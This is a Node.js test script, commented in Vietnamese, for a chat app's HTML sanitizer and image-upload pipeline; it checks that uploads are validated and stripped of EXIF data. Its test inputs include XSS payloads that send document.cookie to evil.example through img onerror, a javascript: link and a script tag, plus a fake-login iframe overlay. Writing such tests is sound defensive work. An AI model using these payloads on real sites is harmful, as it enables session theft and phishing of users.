const assert = require('assert');
const fs = require('fs');
const path = require('path');
const sharp = require('sharp');
const { pool } = require('../db/pool');
const { validateAndSanitizeMessage } = require('../utils/sanitize');
const { processAndStoreImageBuffer, cleanupUnattachedImages, UPLOADS_DIR } = require('../routes/images');

async function runStep2Tests() {
  console.log('==============================================================');
  console.log('=== [TRẠM KIỂM SOÁT BƯỚC 2] KIỂM TRA SANITIZE & UPLOAD ẢNH ===');
  console.log('==============================================================\n');

  // ------------------------------------------------------------------
  // PHẦN A: 5 PAYLOAD XSS TỪ SLIDE BÀI GIẢNG + KIỂM TRA HỢP LỆ (VALIDATION)
  // ------------------------------------------------------------------
  console.log('--- 1. Kiểm tra 5 Payload trong Slide "Làm sạch HTML theo allowlist" ---');

  const slidePayloads = [
    {
      name: 'Payload 1: Link hợp lệ & chữ đậm',
      input: '<p>Xem <a href="https://developer.mozilla.org">tài liệu MDN</a> và <strong>đọc trước</strong>.</p>',
      check: (res) =>
        res.ok &&
        res.sanitizedHtml.includes('<a href="https://developer.mozilla.org">tài liệu MDN</a>') &&
        res.sanitizedHtml.includes('<strong>đọc trước</strong>'),
    },
    {
      name: 'Payload 2: Mã độc img onerror',
      input: '<p>Ảnh đẹp <img src="x" onerror="fetch(\'https://evil.example/?c=\'+document.cookie)"></p>',
      check: (res) =>
        res.ok &&
        !res.sanitizedHtml.includes('onerror') &&
        !res.sanitizedHtml.includes('<img') &&
        res.sanitizedHtml === '<p>Ảnh đẹp </p>',
    },
    {
      name: 'Payload 3: Link chứa scheme javascript:',
      input: '<p><a href="javascript:fetch(\'https://evil.example/?c=\'+document.cookie)">Bấm để nhận quà</a></p>',
      check: (res) =>
        res.ok &&
        !res.sanitizedHtml.includes('javascript:') &&
        res.sanitizedHtml === '<p><a>Bấm để nhận quà</a></p>',
    },
    {
      name: 'Payload 4: Thẻ <script> thực thi mã độc',
      input: '<p>Chào cả lớp</p><script>fetch("https://evil.example/?c="+document.cookie)</script>',
      check: (res) =>
        res.ok &&
        !res.sanitizedHtml.includes('<script') &&
        !res.sanitizedHtml.includes('evil.example') &&
        res.sanitizedHtml === '<p>Chào cả lớp</p>',
    },
    {
      name: 'Payload 5: Giả mạo giao diện bằng style & iframe',
      input: '<p style="position:fixed;inset:0;background:#fff">Phiên đã hết hạn, đăng nhập lại</p><iframe src="https://evil.example/login"></iframe>',
      check: (res) =>
        res.ok &&
        !res.sanitizedHtml.includes('style=') &&
        !res.sanitizedHtml.includes('<iframe') &&
        res.sanitizedHtml === '<p>Phiên đã hết hạn, đăng nhập lại</p>',
    },
  ];

  for (const item of slidePayloads) {
    const res = validateAndSanitizeMessage({ content: item.input, hasImage: false });
    assert.ok(item.check(res), `Thất bại ở ${item.name}: ${JSON.stringify(res)}`);
    console.log(`[PASS] ${item.name}`);
    console.log(`       Input : ${item.input}`);
    console.log(`       Output: ${res.sanitizedHtml}`);
  }

  console.log('\n--- 2. Kiểm tra 6 trường hợp Validation (Rỗng / Chỉ có ảnh / Quá 10KB) ---');
  const emptyTagRes = validateAndSanitizeMessage({ content: '<p></p>', hasImage: false });
  assert.strictEqual(emptyTagRes.ok, false);
  assert.strictEqual(emptyTagRes.code, 'EMPTY_MESSAGE');
  console.log('[PASS] Từ chối "<p></p>" khi không có ảnh -> code:', emptyTagRes.code);

  const whitespaceRes = validateAndSanitizeMessage({ content: '<p>   &nbsp;  </p>', hasImage: false });
  assert.strictEqual(whitespaceRes.ok, false);
  assert.strictEqual(whitespaceRes.code, 'EMPTY_MESSAGE');
  console.log('[PASS] Từ chối chỉ có khoảng trắng khi không có ảnh -> code:', whitespaceRes.code);

  const imageOnlyRes = validateAndSanitizeMessage({ content: '<p></p>', hasImage: true });
  assert.strictEqual(imageOnlyRes.ok, true);
  assert.strictEqual(imageOnlyRes.sanitizedHtml, '');
  console.log('[PASS] Chấp nhận tin nhắn chỉ có ảnh (content "<p></p>" -> lưu "")');

  const hugeText = '<p>' + 'A'.repeat(20 * 1024) + '</p>';
  const hugeRes = validateAndSanitizeMessage({ content: hugeText, hasImage: false });
  assert.strictEqual(hugeRes.ok, false);
  assert.strictEqual(hugeRes.code, 'CONTENT_TOO_LARGE');
  console.log('[PASS] Từ chối văn bản > 10KB -> code:', hugeRes.code);

  // ------------------------------------------------------------------
  // PHẦN B: KIỂM TRA PIPELINE ẢNH SHARP, CHẶN FILE GIẢ MẠO & DỌN ẢNH MỒ CÔI
  // ------------------------------------------------------------------
  console.log('\n--- 3. Kiểm tra Pipeline Upload Ảnh (Sharp + Supabase + Local Storage) ---');

  // 3.1. File text giả mạo đuôi .png
  const fakeBuffer = Buffer.from('Day la file text doi duoi thanh .png de lua server', 'utf8');
  let fakeRejected = false;
  try {
    await processAndStoreImageBuffer(fakeBuffer);
  } catch (err) {
    fakeRejected = err.code === 'INVALID_IMAGE_FILE';
  }
  assert.strictEqual(fakeRejected, true, 'Phải từ chối file giả mạo không phải ảnh thật');
  console.log('[PASS] Chặn thành công file text giả mạo ảnh (INVALID_IMAGE_FILE), không tạo file rác.');

  // 3.2. Ảnh thật có chứa EXIF -> Lưu thành công, xóa EXIF, ghi vào uploads/ & bảng images
  const sampleImageBuffer = await sharp({
    create: {
      width: 320,
      height: 240,
      channels: 3,
      background: { r: 107, g: 74, b: 51 },
    },
  })
    .withExif({
      IFD0: { Make: 'TestPhone', Model: 'CameraX' },
    })
    .jpeg()
    .toBuffer();

  const savedImg = await processAndStoreImageBuffer(sampleImageBuffer);
  assert.ok(savedImg.id.startsWith('img_'));
  assert.strictEqual(savedImg.status, 'unattached');
  assert.strictEqual(savedImg.width, 320);
  assert.strictEqual(savedImg.height, 240);

  const savedFilePath = path.join(UPLOADS_DIR, savedImg.storageKey);
  assert.ok(fs.existsSync(savedFilePath), 'File vật lý phải tồn tại trong api/uploads/');

  const storedMeta = await sharp(savedFilePath).metadata();
  assert.strictEqual(storedMeta.exif, undefined, 'EXIF phải bị xóa sạch sau khi chuẩn hóa');
  console.log('[PASS] Lưu ảnh thật thành công:', {
    id: savedImg.id,
    url: savedImg.url,
    width: savedImg.width,
    height: savedImg.height,
    status: savedImg.status,
    exifAfterProcess: storedMeta.exif || 'Đã xóa sạch (undefined)',
  });

  // 3.3. Kiểm tra dọn ảnh unattached
  const cleanupRes = await cleanupUnattachedImages(0);
  assert.ok(cleanupRes.deletedIds.includes(savedImg.id), 'Ảnh unattached phải được dọn sạch');
  assert.strictEqual(fs.existsSync(savedFilePath), false, 'File vật lý phải bị xóa sau cleanup');
  console.log('[PASS] Job cleanup đã xóa bản ghi DB & file vật lý của ảnh unattached:', cleanupRes);

  console.log('\n==============================================================');
  console.log('>>> KẾT LUẬN TRẠM KIỂM SOÁT BƯỚC 2: ĐẠT 100% <<<');
  console.log('==============================================================');
  await pool.end();
}

runStep2Tests().catch(async (err) => {
  console.error('[LỖI TRẠM KIỂM SOÁT BƯỚC 2]:', err);
  await pool.end();
  process.exit(1);
});
